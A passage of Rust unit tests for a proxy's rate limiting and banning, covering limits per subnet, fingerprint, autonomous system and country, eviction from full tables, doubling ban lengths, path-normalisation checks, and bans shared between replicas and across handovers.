    fn addresses_are_counted_per_user() {
        assert_eq!(subject(ip("203.0.113.9")), ip("203.0.113.9"));
        assert_eq!(subject(ip("::ffff:203.0.113.9")), ip("203.0.113.9"));
        assert_eq!(subject(ip("2001:db8:1:2:3:4:5:6")), ip("2001:db8:1:2::"));
        assert_eq!(subject(ip("2001:db8:1:2::1")), ip("2001:db8:1:2::"));
    }

    #[test]
    fn a_full_table_lets_go_of_those_counted_least() {
        // A shard full of clients: most asked once, some a few times, and
        // one in sixteen is close to a limit.
        let asked = |n: u32| match n % 16 {
            0 => 40,
            1..=3 => 5,
            _ => 1,
        };
        let full = || -> HashMap<IpAddr, Window> {
            let clients = (0..MAX_CLIENTS as u32).map(|n| {
                let mut window = Window::default();
                window.roll(10);
                window.current = asked(n);
                (IpAddr::V4(n.into()), window)
            });
            clients.collect()
        };
        let left = |map: &HashMap<IpAddr, Window>, asked: u32| {
            let asked = map.values().filter(|window| window.current == asked);
            asked.count()
        };
        let (new, at) = (ip("203.0.113.1"), 600_000);
        let mut no_room = [0, 0];

        // A new client gets in. An eighth of the others go for it, and all
        // of those had asked once.
        let mut map = full();
        assert!(entry(&mut map, &mut no_room, new, at, 10, false).is_some());
        assert_eq!(map.len(), MAX_CLIENTS - MAKE_ROOM + 1);
        assert_eq!(left(&map, 40), MAX_CLIENTS / 16);
        assert_eq!(left(&map, 5), MAX_CLIENTS * 3 / 16);
        assert_eq!(left(&map, 1), MAX_CLIENTS * 3 / 4 - MAKE_ROOM);
        // There is room for as many again before anyone else has to go, and
        // a client that is there needs none.
        for n in 0..MAKE_ROOM as u32 - 1 {
            let another = IpAddr::V4((0x0A00_0000 + n).into());
            assert!(entry(&mut map, &mut no_room, another, at, 10, false).is_some());
        }
        assert_eq!(map.len(), MAX_CLIENTS);
        assert!(entry(&mut map, &mut no_room, new, at, 10, false).is_some());
        assert_eq!(map.len(), MAX_CLIENTS);
        // The next to come pushes out those that came with nothing counted
        // yet, and the first of those that asked once: nobody who asked
        // more often.
        assert!(entry(&mut map, &mut no_room, ip("203.0.113.2"), at, 10, false).is_some());
        assert_eq!(left(&map, 40), MAX_CLIENTS / 16);
        assert_eq!(left(&map, 5), MAX_CLIENTS * 3 / 16);
        // Where few asked so little, those who asked more go as well, but
        // never one more than it takes.
        let mut map = full();
        map.retain(|_, window| window.current != 1);
        for n in 0..MAX_CLIENTS as u32 * 3 / 4 {
            let mut window = Window::default();
            window.roll(10);
            window.current = 40;
            map.insert(IpAddr::V4((0x0B00_0000 + n).into()), window);
        }
        assert_eq!(map.len(), MAX_CLIENTS);
        assert!(entry(&mut map, &mut no_room, new, at, 10, false).is_some());
        assert_eq!(map.len(), MAX_CLIENTS - MAKE_ROOM + 1);
        assert_eq!(left(&map, 5), MAX_CLIENTS * 3 / 16 - MAKE_ROOM);
        assert_eq!(left(&map, 40), MAX_CLIENTS * 13 / 16);

        // What is too old to matter goes all at once, however much it was.
        let mut map = full();
        assert!(entry(&mut map, &mut no_room, new, at, 12, false).is_some());
        assert_eq!(map.len(), 1);
        assert_eq!(no_room, [0, 0]);

        // A shard full of banned clients has nobody to let go of. A new
        // client is not counted then, and nobody looks again for a moment.
        let mut bans: HashMap<IpAddr, Offender> = HashMap::new();
        for n in 0..MAX_CLIENTS as u32 {
            let banned = Offender {
                until: at + 500,
                ..Offender::default()
            };
            bans.insert(IpAddr::V4(n.into()), banned);
        }
        assert!(entry(&mut bans, &mut no_room, new, at, 10, false).is_none());
        assert_eq!(no_room, [at + NO_ROOM, 0]);
        assert!(entry(&mut bans, &mut no_room, new, at + 600, 10, false).is_none());
        assert_eq!(bans.len(), MAX_CLIENTS);
        // Once the moment is over, the bans that have ended go.
        assert!(entry(&mut bans, &mut no_room, new, at + NO_ROOM, 10, false).is_some());
        assert_eq!(bans.len(), 1);
        // A ban stays, whoever else needs the room.
        let mut bans: HashMap<IpAddr, Offender> = HashMap::new();
        for n in 0..MAX_CLIENTS as u32 {
            let mut offender = Offender::default();
            offender.failures.roll(10);
            offender.failures.current = 2;
            if n.is_multiple_of(2) {
                offender.until = at + 500;
            }
            bans.insert(IpAddr::V4(n.into()), offender);
        }
        let mut no_room = [0, 0];
        assert!(entry(&mut bans, &mut no_room, new, at, 10, false).is_some());
        assert_eq!(bans.len(), MAX_CLIENTS - MAKE_ROOM + 1);
        assert_eq!(
            bans.values().filter(|o| o.until > at).count(),
            MAX_CLIENTS / 2
        );
    }

    #[test]
    fn a_limit_holds_however_its_own_path_is_written() {
        let s = security(
            "spelled.test",
            " rate_limit /Account/Login 1/min\n rate_limit /signin/ 1/min\n rate_limit /xmlrpc* 1/min",
        );
        // Each in lower case, which is its own loosest reading, from a
        // client of its own.
        for (n, path) in ["/account/login", "/signin", "/xmlrpc.php"]
            .into_iter()
            .enumerate()
        {
            let client = s.subject(Some(ip(&format!("203.0.113.{n}")))).unwrap();
            let request = request("POST", path);
            assert!(s.limited(&request, client).is_none(), "{path}");
            assert!(s.limited(&request, client).is_some(), "{path}");
        }
        // And one that is encoded, held to the rule that ends in no slash.
        let client = s.subject(Some(ip("203.0.113.9"))).unwrap();
        let plain = crate::path::plain("/%78mlrpc.php").unwrap();
        let (request, loose) = (request("POST", &plain), crate::path::loose(&plain).unwrap());
        assert!(
            s.limited_however_read(&request, &loose, client, None, false)
                .is_none()
        );
        assert!(
            s.limited_however_read(&request, &loose, client, None, false)
                .is_some()
        );
    }

    /// Requests that come at once get no more than the limit between them:
    /// one that finds the limit full when it is counted is refused, though
    /// there was room when it looked.
    #[test]
    fn a_limit_holds_for_requests_at_once() {
        // An hour: a round across the edge of a minute may have six, as a
        // limit allows.
        let s = security("crowd.test", " rate_limit 5/h");
        let home = request("GET", "/");
        for round in 0..200u32 {
            let client = ip(&format!("203.0.{}.{}", round / 250, round % 250 + 1));
            let start = std::sync::Barrier::new(8);
            let passed: usize = std::thread::scope(|scope| {
                let threads: Vec<_> = (0..8)
                    .map(|_| {
                        scope.spawn(|| {
                            start.wait();
                            (0..4)
                                .filter(|_| s.limited(&home, client).is_none())
                                .count()
                        })
                    })
                    .collect();
                threads.into_iter().map(|t| t.join().unwrap()).sum()
            });
            assert_eq!(passed, 5, "round {round}");
        }
    }

    #[test]
    fn rate_limits_apply_by_matcher() {
        let s = security(
            "limits.test",
            " rate_limit 5/min\n rate_limit /login 2/min\n exempt 10.0.0.0/8",
        );
        let client = s.subject(Some(ip("203.0.113.5"))).unwrap();
        assert!(s.subject(Some(ip("10.1.2.3"))).is_none());
        assert!(s.subject(None).is_none());

        let login = request("POST", "/login");
        assert!(s.limited(&login, client).is_none());
        assert!(s.limited(&login, client).is_none());
        let hit = s.limited(&login, client).unwrap();
        assert!(hit.refused);
        assert_eq!((hit.what, hit.rule), ("limited", "rate_limit /login 2/min"));
        // The two logins also count against the site's limit; the refused
        // one does not.
        let home = request("GET", "/");
        for _ in 0..3 {
            assert!(s.limited(&home, client).is_none());
        }
        let hit = s.limited(&home, client).unwrap();
        assert_eq!(hit.rule, "rate_limit 5/min");
        // Someone else is not affected.
        assert!(s.limited(&home, ip("203.0.113.6")).is_none());

        let counted: Vec<_> = events()
            .into_iter()
            .filter(|(site, ..)| site == "limits.test")
            .map(|(_, rule, action, n)| (rule, action, n))
            .collect();
        assert_eq!(
            counted,
            [
                ("rate_limit", "refused", 2),
                ("rate_limit", "counted", 0),
                ("ban", "refused", 0),
                ("ban", "counted", 0)
            ]
        );
    }

    /// A limit for a subnet counts every address in it together: a /24 of
    /// IPv4 and a /48 of IPv6, and no further.
    #[test]
    fn a_limit_per_subnet_counts_its_addresses_together() {
        let s = security(
            "subnet.test",
            " rate_limit 3/min per subnet\n rate_limit 2/min",
        );
        let home = request("GET", "/");
        // Three from one /24, each from an address of its own.
        for last in [1, 2, 3] {
            assert!(s.limited(&home, ip(&format!("203.0.113.{last}"))).is_none());
        }
        let hit = s.limited(&home, ip("203.0.113.254")).unwrap();
        assert_eq!(hit.rule, "rate_limit 3/min per subnet");
        // The /24 beside it has its own, and in it a client its own.
        assert!(s.limited(&home, ip("203.0.112.254")).is_none());
        assert!(s.limited(&home, ip("203.0.112.254")).is_none());
        let hit = s.limited(&home, ip("203.0.112.254")).unwrap();
        assert_eq!(hit.rule, "rate_limit 2/min");
        assert!(s.limited(&home, ip("203.0.112.1")).is_none());
        // IPv6: a /48 together, whatever /64 of it.
        for net in ["1", "2", "ffff"] {
            assert!(
                s.limited(&home, ip(&format!("2001:db8:7:{net}::1")))
                    .is_none()
            );
        }
        assert!(s.limited(&home, ip("2001:db8:7:abcd::9")).is_some());
        assert!(s.limited(&home, ip("2001:db8:8:abcd::9")).is_none());
        assert_eq!(subnet(ip("198.51.100.77")), ip("198.51.100.0"));
        assert_eq!(subnet(ip("2001:db8:7:abcd:1:2:3:4")), ip("2001:db8:7::"));
    }

    /// A limit per fingerprint counts a kind of program whatever addresses
    /// it comes from, alone or within a part of the net or at an address.
    /// A limit for the time of an attack counts nothing before, and then
    /// only the requests it is for.
    #[test]
    fn a_limit_for_an_attack_counts_while_the_site_is_under_one() {
        let home = request("GET", "/");
        let loose = Loose::default();
        let s = security(
            "then.test",
            " under_attack on\n rate_limit 4/min\n rate_limit 2/min per fingerprint under_attack",
        );
        assert!(s.limits_under_attack());
        let tool = Some(0x1111_2222_3333_4444);
        let asked = |from: &str, attacked: bool| {
            s.limited_however_read(&home, &loose, ip(from), tool, attacked)
                .map(|hit| (hit.refused, hit.shared, hit.rule.to_string()))
        };
        // Not under attack, or spared: the limit of every day alone, which
        // the fourth request fills.
        for _ in 0..4 {
            assert_eq!(asked("198.51.100.1", false), None);
        }
        let own = asked("198.51.100.1", false).unwrap();
        assert_eq!(own, (true, false, "rate_limit 4/min".to_string()));
        // Under attack, what looks like the same program is counted
        // together from wherever it comes, and nothing of what came before.
        assert_eq!(asked("198.51.100.2", true), None);
        assert_eq!(asked("198.51.100.3", true), None);
        let then = asked("198.51.100.4", true).unwrap();
        let rule = "rate_limit 2/min per fingerprint under_attack";
        assert_eq!(then, (true, true, rule.to_string()));
        // What is spared is not refused by it, nor counted.
        assert_eq!(asked("198.51.100.5", false), None);
        // One that is only tried notes what it would do.
        let tried = security(
            "tried.test",
            " under_attack on\n rate_limit 1/min under_attack count",
        );
        let asked = |attacked| {
            (tried.limited_however_read(&home, &loose, ip("198.51.100.1"), None, attacked))
                .map(|hit| (hit.refused, hit.what))
        };
        assert_eq!(asked(false), None);
        assert_eq!(asked(true), None);
        assert_eq!(asked(false), None);
        assert_eq!(asked(true), Some((false, "would_limit")));
        // And a site without one says so.
        assert!(!security("none.test", " rate_limit 4/min").limits_under_attack());
        // A connection that was reset before it was asked is not refused
        // for a limit that goes by who holds a pass.
        let only = security(
            "only.test",
            " under_attack on\n rate_limit 1/min under_attack",
        );
        assert!(!only.refuses_by_address(&home, &loose));
    }

    #[test]
    fn a_limit_per_fingerprint_counts_a_kind_of_program_together() {
        let home = request("GET", "/");
        let (tool, browser) = (0x1111_2222_3333_4444, 0x5555_6666_7777_8888);
        let s = security("print.test", " rate_limit 3/min per fingerprint");
        // From an address each, of the net as a whole.
        for last in 1..=3 {
            let from = ip(&format!("198.{last}.100.7"));
            assert!(s.limited_as(&home, from, tool).is_none());
        }
        let hit = s.limited_as(&home, ip("203.0.113.9"), tool).unwrap();
        assert!(hit.refused);
        assert_eq!(hit.rule, "rate_limit 3/min per fingerprint");
        assert!(s.limited_as(&home, ip("2001:db8::1"), tool).is_some());
        // Another kind of program has its own count, from the same address
        // too.
        assert!(s.limited_as(&home, ip("203.0.113.9"), browser).is_none());
        // What such a limit refuses is not the one client's doing.
        assert!(hit.shared);
        // What has none is counted by its client: not with the others that
        // have none.
        for last in 1..=5 {
            let from = ip(&format!("192.0.2.{last}"));
            assert!(s.limited(&home, from).is_none());
        }
        for _ in 0..2 {
            assert!(s.limited(&home, ip("192.0.2.1")).is_none());
        }
        // And then what it refuses is that client's own doing.
        assert!(!s.limited(&home, ip("192.0.2.1")).unwrap().shared);

        // Whether a refusal is shared goes by what the request was counted
        // under.
        for (per, with_print, without) in [
            ("", false, false),
            (" per subnet", true, true),
            (" per subnet fingerprint", true, true),
            (" per client fingerprint", false, false),
            (" per fingerprint", true, false),
        ] {
            let rule = format!("rate_limit 1/min{per}");
            let s = security(&format!("shared{}.test", per.len()), &format!(" {rule}"));
            // The other in another part of the net, with a count of its own.
            let (one, other) = (ip("198.51.100.1"), ip("203.0.113.9"));
            assert!(s.limited_as(&home, one, tool).is_none());
            let hit = s.limited_as(&home, one, tool).unwrap();
            assert_eq!(hit.shared, with_print, "{rule}");
            assert!(s.limited(&home, other).is_none());
            assert_eq!(s.limited(&home, other).unwrap().shared, without, "{rule}");
        }

        // Where a shared limit and the client's own are both full, its own
        // is the one that refuses, whichever is written first.
        for rules in [
            " rate_limit 2/min per fingerprint\n rate_limit 1/min",
            " rate_limit 1/min\n rate_limit 2/min per fingerprint",
        ] {
            let s = security(&format!("both{}.test", rules.find("per").unwrap()), rules);
            let (one, other) = (ip("198.51.100.1"), ip("203.0.113.1"));
            assert!(s.limited_as(&home, one, tool).is_none());
            assert!(s.limited_as(&home, other, tool).is_none());
            // Both are full for the first client; only the shared one for a
            // third.
            let hit = s.limited_as(&home, one, tool).unwrap();
            assert_eq!((hit.rule, hit.shared), ("rate_limit 1/min", false));
            let hit = s.limited_as(&home, ip("192.0.2.1"), tool).unwrap();
            assert_eq!(
                (hit.rule, hit.shared),
                ("rate_limit 2/min per fingerprint", true)
            );
        }

        // Within a part of the net: the same kind of program in another
        // part is somebody else, and so is another kind in the same.
        let s = security(
            "print-subnet.test",
            " rate_limit 2/min per fingerprint subnet",
        );
        assert!(s.limited_as(&home, ip("198.51.100.1"), tool).is_none());
        assert!(s.limited_as(&home, ip("198.51.100.2"), tool).is_none());
        assert!(s.limited_as(&home, ip("198.51.100.3"), tool).is_some());
        assert!(s.limited_as(&home, ip("198.51.101.3"), tool).is_none());
        assert!(s.limited_as(&home, ip("198.51.100.3"), browser).is_none());
        // Without one, by the part of the net.
        assert!(s.limited(&home, ip("192.0.2.1")).is_none());
        assert!(s.limited(&home, ip("192.0.2.2")).is_none());
        assert!(s.limited(&home, ip("192.0.2.3")).is_some());

        // At an address: one program of a kind there, and not the other
        // kind beside it.
        let s = security(
            "print-client.test",
            " rate_limit 2/min per client fingerprint",
        );
        assert!(s.limited_as(&home, ip("198.51.100.1"), tool).is_none());
        assert!(s.limited_as(&home, ip("198.51.100.1"), tool).is_none());
        assert!(s.limited_as(&home, ip("198.51.100.1"), tool).is_some());
        assert!(s.limited_as(&home, ip("198.51.100.1"), browser).is_none());
        assert!(s.limited_as(&home, ip("198.51.100.2"), tool).is_none());
    }

    /// What a fingerprint is counted under is no client's address, and
    /// stays what it is where addresses are cut to what is kept of them.
    #[test]
    fn a_fingerprint_is_counted_under_an_address_of_its_own() {
        let of = |print: u64| Wide {
            print: Some(print),
            ..Wide::default()
        };
        let print = 0x1111_2222_3333_4444;
        let alone = made_up(None, of(print));
        let IpAddr::V6(v6) = alone else {
            panic!("{alone}")
        };
        assert_eq!(v6.segments()[0], 0xff01);
        assert_eq!(v6.segments()[4..], [0; 4]);
        assert_eq!(subject(alone), alone);
        assert_eq!(made_up(None, of(print)), alone);
        let asn = |asn: u32| Wide {
            asn: Some(asn),
            ..Wide::default()
        };
        let country = |country: &[u8; 2]| Wide {
            country: Some(*country),
            ..Wide::default()
        };
        let others = [
            made_up(None, of(print + 1)),
            made_up(Some(ip("198.51.100.1")), of(print)),
            made_up(Some(ip("198.51.100.2")), of(print)),
            made_up(Some(ip("2001:db8::")), of(print)),
            made_up(Some(ip("::ffff:198.51.100.1")), of(print)),
            made_up(None, asn(64_500)),
            made_up(None, asn(64_501)),
            // The letters of a country are no number of a system.
            made_up(None, asn(u32::from_be_bytes(*b"\0\0DE"))),
            made_up(None, country(b"DE")),
            made_up(None, country(b"NL")),
            made_up(
                None,
                Wide {
                    asn: Some(64_500),
                    ..of(print)
                },
            ),
            made_up(
                None,
                Wide {
                    country: Some(*b"DE"),
                    ..asn(64_500)
                },
            ),
            made_up(Some(ip("198.51.100.0")), asn(64_500)),
        ];
        for (at, other) in others.iter().enumerate() {
            assert_ne!(*other, alone);
            assert_eq!(subject(*other), *other);
            assert!(!others[..at].contains(other), "{at}");
        }
    }

    /// A limit per autonomous system or country counts every address of
    /// one together, from the database that `geoip` names.
    #[test]
    fn a_limit_per_system_or_country_counts_its_addresses_together() {
        crate::geo::tests::in_use();
        let home = request("GET", "/");
        // AS 64500 has two /24 and a /48.
        let s = security("asn.test", " rate_limit 3/min per asn");
        assert!(s.limited(&home, ip("198.51.100.1")).is_none());
        assert!(s.limited(&home, ip("198.51.101.1")).is_none());
        assert!(s.limited(&home, ip("2001:db8:1::1")).is_none());
        let hit = s.limited(&home, ip("198.51.100.200")).unwrap();
        assert_eq!(hit.rule, "rate_limit 3/min per asn");
        // Which the others of the system brought about as much as this
        // client.
        assert!(hit.shared);
        // The database is asked with the address as it is: half of a /64
        // may be of another system than the /64 that a client of IPv6 is
        // counted under.
        assert!(s.limited(&home, ip("2001:db8:2:0:8000::1")).unwrap().shared);
        assert!(s.limited(&home, ip("2001:db8:2::1")).is_none());
        // Another system in the same country is somebody else.
        assert!(s.limited(&home, ip("203.0.113.1")).is_none());
        // An address of no known system is counted by itself, not with
        // the others of none.
        for last in [200, 201] {
            for _ in 0..3 {
                assert!(s.limited(&home, ip(&format!("192.0.2.{last}"))).is_none());
            }
            // And is refused for what it did itself.
            let hit = s.limited(&home, ip(&format!("192.0.2.{last}"))).unwrap();
            assert!(!hit.shared);
        }
        assert!(s.limited(&home, ip("100.64.0.1")).is_none());

        let s = security("country.test", " rate_limit 3/min per country");
        assert!(s.limited(&home, ip("198.51.100.1")).is_none());
        assert!(s.limited(&home, ip("203.0.113.1")).is_none());
        assert!(s.limited(&home, ip("2001:db8:1::1")).is_none());
        assert!(s.limited(&home, ip("203.0.113.2")).unwrap().shared);
        assert!(s.limited(&home, ip("192.0.2.1")).is_none());
        assert!(s.limited(&home, ip("192.0.2.201")).is_none());

        // With a fingerprint: a kind of program within one system. Where
        // one of the two is missing, the request is counted by its client:
        // not by the other alone, which would be all of that kind of
        // program anywhere.
        let (tool, browser) = (0x1111_2222_3333_4444, 0x5555_6666_7777_8888);
        let s = security("asn-print.test", " rate_limit 2/min per asn fingerprint");
        assert!(s.limited_as(&home, ip("198.51.100.1"), tool).is_none());
        assert!(s.limited_as(&home, ip("198.51.101.1"), tool).is_none());
        assert!(s.limited_as(&home, ip("198.51.100.2"), tool).is_some());
        assert!(s.limited_as(&home, ip("198.51.100.2"), browser).is_none());
        assert!(s.limited_as(&home, ip("203.0.113.1"), tool).is_none());
        for last in [200, 201, 202] {
            assert!(
                s.limited_as(&home, ip(&format!("192.0.2.{last}")), tool)
                    .is_none()
            );
        }
        for last in [1, 2, 3] {
            assert!(
                s.limited(&home, ip(&format!("198.51.100.{last}")))
                    .is_none()
            );
        }
    }

    #[test]
    fn count_mode_refuses_nothing() {
        let s = security("count.test", " rate_limit 2/min count");
        let client = ip("203.0.113.5");
        let home = request("GET", "/");
        assert!(s.limited(&home, client).is_none());
        assert!(s.limited(&home, client).is_none());
        let hit = s.limited(&home, client).unwrap();
        assert!(!hit.refused);
        assert_eq!(
            (hit.what, hit.rule),
            ("would_limit", "rate_limit 2/min count")
        );
    }

    /// The bans that a take-back would write are held, whatever becomes of
    /// the config that had them: a proxy that has handed over lets go of
    /// its config at the end of its grace period, and may take the work
    /// back after that.
    #[test]
    fn bans_held_for_a_take_back_outlive_the_config() {
        let s = security("held.test", " ban for 10m after 3 failures");
        let client = ip("198.18.7.78");
        for _ in 0..3 {
            s.failed(client);
        }
        let held = held();
        drop(s);
        let mut written = Vec::new();
        crate::takeover::write_state(&mut written).unwrap();
        let written = String::from_utf8_lossy(&written);
        assert!(written.contains("198.18.7.78"), "{written}");
        drop(held);
        let mut written = Vec::new();
        crate::takeover::write_state(&mut written).unwrap();
        assert!(!String::from_utf8_lossy(&written).contains("198.18.7.78"));
    }

    /// What a proxy that takes the work back writes of its clients before
    /// it becomes a new program, the program takes up: a ban in force is
    /// in force still.
    #[test]
    fn bans_written_for_the_program_after_are_taken_up() {
        let s = security("kept.test", " ban for 10m after 3 failures");
        let client = ip("198.18.7.77");
        for _ in 0..3 {
            s.failed(client);
        }
        assert!(s.banned(client).is_some());
        let mut written = Vec::new();
        crate::takeover::write_state(&mut written).unwrap();
        assert!(written.ends_with(b"state end\n"));
        // Only what is of this test's site: the other tests that run
        // meanwhile are not to have the bans they lifted come back.
        let mut ours = Vec::new();
        let mut rest = &written[..];
        while let Some(end) = rest.iter().position(|b| *b == b'\n') {
            let line = std::str::from_utf8(&rest[..end]).unwrap();
            rest = &rest[end + 1..];
            let words: Vec<&str> = line.split(' ').collect();
            if words[..2] == ["state", "end"] {
                break;
            }
            let length: usize = words[2].parse().unwrap();
            let (message, after) = rest.split_at(length);
            rest = after;
            if words[1] != "bans" {
                continue;
            }
            let all: serde_json::Value = serde_json::from_slice(message).unwrap();
            let mine: Vec<_> = (all.as_array().unwrap().iter())
                .filter(|item| item["banned"]["site"] == "kept.test")
                .collect();
            if mine.is_empty() {
                continue;
            }
            let message = serde_json::to_vec(&mine).unwrap();
            ours.extend_from_slice(format!("state bans {}\n", message.len()).as_bytes());
            ours.extend_from_slice(&message);
        }
        ours.extend_from_slice(b"state end\n");
        unban(client);
        assert!(s.banned(client).is_none());
        crate::takeover::passed_on(&mut &ours[..]);
        assert!(s.banned(client).is_some());
    }

    #[test]
    fn bans_follow_failures() {
        let s = security("ban.test", " ban for 10m after 3 failures");
        let client = ip("203.0.113.5");
        assert!(s.failure(401) && s.failure(403) && !s.failure(404) && !s.failure(429));
        s.failed(client);
        s.failed(client);
        assert!(s.banned(client).is_none());
        s.failed(client);
        let hit = s.banned(client).unwrap();
        assert!(hit.refused);
        assert_eq!(
            (hit.what, hit.rule),
            ("banned", "ban for 10m after 3 failures")
        );
        assert!(s.banned(ip("203.0.113.6")).is_none());

        // A reload that keeps the rule keeps the ban.
        let again = security("ban.test", " ban for 10m after 3 failures");
        assert!(again.banned(client).is_some());
        // Whoever runs the proxy sees it and can lift it.
        let listed: Vec<_> = bans()
            .into_iter()
            .filter(|b| b.site == "ban.test")
            .collect();
        assert_eq!(listed.len(), 1);
        assert_eq!(listed[0].client, client);
        assert!((590..=600).contains(&listed[0].seconds_left));
        assert_eq!(unban(client), 1);
        assert!(s.banned(client).is_none());
        assert_eq!(unban(client), 0);
    }

    /// As if this much time had gone by for the client on this site, as
    /// far as its ban goes: in milliseconds.
    fn later(s: &Security, client: IpAddr, time: u64) {
        let bans = &s.ban.as_ref().unwrap().bans;
        let mut shard = bans.clients.shard(client);
        let offender = shard.clients.get_mut(&client).unwrap();
        offender.until = offender.until.saturating_sub(time);
        offender.again = offender.again.saturating_sub(time);
    }

    /// For how many minutes a client is banned from a site, and how many
    /// bans came before that one in a row.
    fn banned_for(site: &str, client: IpAddr) -> Option<(u64, u8)> {
        let all = bans();
        let ban = all.iter().find(|b| b.site == site && b.client == client);
        ban.map(|b| (b.seconds_left.div_ceil(60), b.earlier))
    }

    const MINUTE: u64 = 60_000;

    #[test]
    fn bans_get_longer_for_a_client_that_comes_back() {
        let rule = "ban for 10m doubling up to 1h after 2 failures";
        let s = security("longer.test", &format!(" {rule}"));
        let client = ip("203.0.113.120");
        let mut heard = news();
        let ban = || {
            s.failed(client);
            assert!(s.banned(client).is_none());
            s.failed(client);
            banned_for("longer.test", client).unwrap()
        };
        // The first ban is as long as the rule begins with, and nothing
        // counts while it lasts.
        assert_eq!(ban(), (10, 0));
        s.failed(client);
        s.failed(client);
        assert_eq!(banned_for("longer.test", client), Some((10, 0)));
        // It ends, the client is at it again, and is banned for twice as
        // long: so every time, up to the hour that the rule ends with.
        later(&s, client, 10 * MINUTE);
        assert_eq!(ban(), (20, 1));
        // Also when it comes back half an hour after the ban ended.
        later(&s, client, 20 * MINUTE + 30 * MINUTE);
        assert_eq!(ban(), (40, 2));
        later(&s, client, 40 * MINUTE);
        assert_eq!(ban(), (60, 3));
        later(&s, client, 60 * MINUTE + 59 * MINUTE);
        assert_eq!(ban(), (60, 4));
        // The other replicas are told how long each is, and which in the
        // row.
        let mut told = Vec::new();
        while let Ok(news) = heard.try_recv() {
            if let News::Banned {
                client: c,
                seconds,
                earlier,
                ..
            } = news
                && c == client
            {
                told.push((seconds, earlier));
            }
        }
        assert_eq!(told, [(600, 0), (1200, 1), (2400, 2), (3600, 3), (3600, 4)]);
        // Once it has kept out of trouble for as long as the longest ban
        // is, it starts over.
        later(&s, client, 60 * MINUTE + 60 * MINUTE);
        assert_eq!(ban(), (10, 0));
        // And a ban that is lifted is forgotten with those before it.
        later(&s, client, 10 * MINUTE);
        assert_eq!(ban(), (20, 1));
        assert_eq!(unban(client), 1);
        assert_eq!(ban(), (10, 0));
        assert_eq!(unban(client), 1);

        // A rule that does not say so bans for as long every time.
        let s = security("as-long.test", " ban for 10m after 2 failures");
        let ban = || {
            s.failed(client);
            s.failed(client);
            banned_for("as-long.test", client).unwrap()
        };
        assert_eq!(ban(), (10, 0));
        later(&s, client, 10 * MINUTE);
        assert_eq!(ban(), (10, 0));
        assert_eq!(unban(client), 1);
    }

    #[test]
    fn bans_get_no_longer_than_the_numbers_allow() {
        // The longest need not be a multiple of the first.
        assert_eq!(length(600, 1500, 0), 600);
        assert_eq!(length(600, 1500, 1), 1200);
        assert_eq!(length(600, 1500, 2), 1500);
        // However often a client was banned, and however long the times.
        assert_eq!(length(600, 86_400_000, 200), 86_400_000);
        assert_eq!(length(u64::MAX / 3, u64::MAX, 2), u64::MAX);
        assert_eq!(length(1, u64::MAX, 63), 1 << 63);
        assert_eq!(length(1, u64::MAX, 64), u64::MAX);
        // Without `doubling` nothing is remembered once a ban has ended.
        assert_eq!(again(5000, 600, 600), 0);
        assert_eq!(again(5000, 600, 1500), 6500);
        assert_eq!(again(u64::MAX - 5, 600, 1500), u64::MAX);
    }

    #[test]
    fn a_ban_of_no_time_is_no_ban() {
        let rule = "ban for 10m after 3 failures";
        let s = security("none.test", &format!(" {rule}"));
        let client = ip("203.0.113.131");
        // Two failures, and then word from a replica of a ban that is over
        // as it begins: which, taken for a ban, would have the failures
        // start over. Said every few seconds, nobody would ever be banned.
        s.failed(client);
        s.failed(client);
        assert!(!learn("none.test", rule, client, 0, 0));
        assert_eq!(banned_for("none.test", client), None);
        s.failed(client);
        assert!(banned_for("none.test", client).is_some());
        assert_eq!(forget(client), 1);
    }

    /// What a replica says of a client, and what `unban` is given, is the
    /// address it is counted under already: read again as a client's, an
    /// IPv6 /64 of a translator's prefix would be an IPv4 address.
    #[test]
    fn a_subject_that_is_told_is_not_read_again() {
        let _named = crate::client::NAMING_NAT64
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        crate::client::set_nat64(&[
            "3fff:100:122:344::/96".parse().unwrap(),
            "3fff::/32".parse().unwrap(),
        ]);
        let rule = "ban for 10m after 2 failures";
        let _s = security("subjects.test", &format!(" {rule}"));
        // A host of the /64 that a /96 is in, and one whose /64 is what
        // 192.0.2.33 is made into under the /32.
        for (host, kept) in [
            ("3fff:100:122:344:1::5", "3fff:100:122:344::"),
            ("3fff:0:c000:221::1", "3fff:0:c000:221::"),
        ] {
            let (host, kept) = (ip(host), ip(kept));
            assert_eq!(subject(host), kept);
            assert!(learn("subjects.test", rule, kept, 600, 0), "{kept}");
            assert!(banned_anywhere(host).is_some(), "{kept}");
            assert_eq!(forget(kept), 1, "{kept}");
            assert!(learn("subjects.test", rule, kept, 600, 0), "{kept}");
            assert_eq!(unban(kept), 1, "{kept}");
            assert!(banned_anywhere(host).is_none(), "{kept}");
        }
        crate::client::set_nat64(&[]);
    }

    #[test]
    fn earlier_bans_are_known_from_other_replicas() {
        let rule = "ban for 10m doubling up to 1d after 2 failures";
        let s = security("told.test", &format!(" {rule}"));
        let client = ip("203.0.113.121");
        let ban = |client: IpAddr| {
            s.failed(client);
            s.failed(client);
            banned_for("told.test", client).unwrap()
        };
        // Another replica reports a ban as the third in a row. It lasts as
        // long as that one says, and the next one here is the fourth.
        assert!(learn("told.test", rule, client, 2400, 2));
        assert_eq!(banned_for("told.test", client), Some((40, 2)));
        later(&s, client, 40 * MINUTE);
        assert_eq!(ban(client), (80, 3));
        // A replica that has started since knows of none of them, and
        // reports the next as a first. This one knows better, for the one
        // after it.
        later(&s, client, 80 * MINUTE);
        assert!(learn("told.test", rule, client, 600, 0));
        assert_eq!(banned_for("told.test", client), Some((10, 4)));
        later(&s, client, 10 * MINUTE);
        assert_eq!(ban(client), (320, 5));
        assert_eq!(forget(client), 1);

        // Two replicas that ban a client at the same time ban it once: the
        // longer of the two it is, and no later place in the row than
        // either gave it.
        let both = ip("203.0.113.122");
        assert_eq!(ban(both), (10, 0));
        assert!(learn("told.test", rule, both, 1200, 1));
        assert_eq!(banned_for("told.test", both), Some((20, 1)));
        assert!(!learn("told.test", rule, both, 1200, 1));
        assert!(!learn("told.test", rule, both, 600, 0));
        assert_eq!(banned_for("told.test", both), Some((20, 1)));
        assert_eq!(forget(both), 1);

        // Nobody is banned on another's word for longer than the rule here
        // bans for at the most, whatever the other says of the past.
        let other = ip("203.0.113.123");
        assert!(learn("told.test", rule, other, u64::MAX, u8::MAX));
        assert_eq!(banned_for("told.test", other), Some((24 * 60, u8::MAX)));
        later(&s, other, 24 * 60 * MINUTE);
        assert_eq!(ban(other), (24 * 60, u8::MAX));
        assert_eq!(forget(other), 1);
    }

    #[test]
    fn a_replica_that_starts_is_told_of_bans_that_ended() {
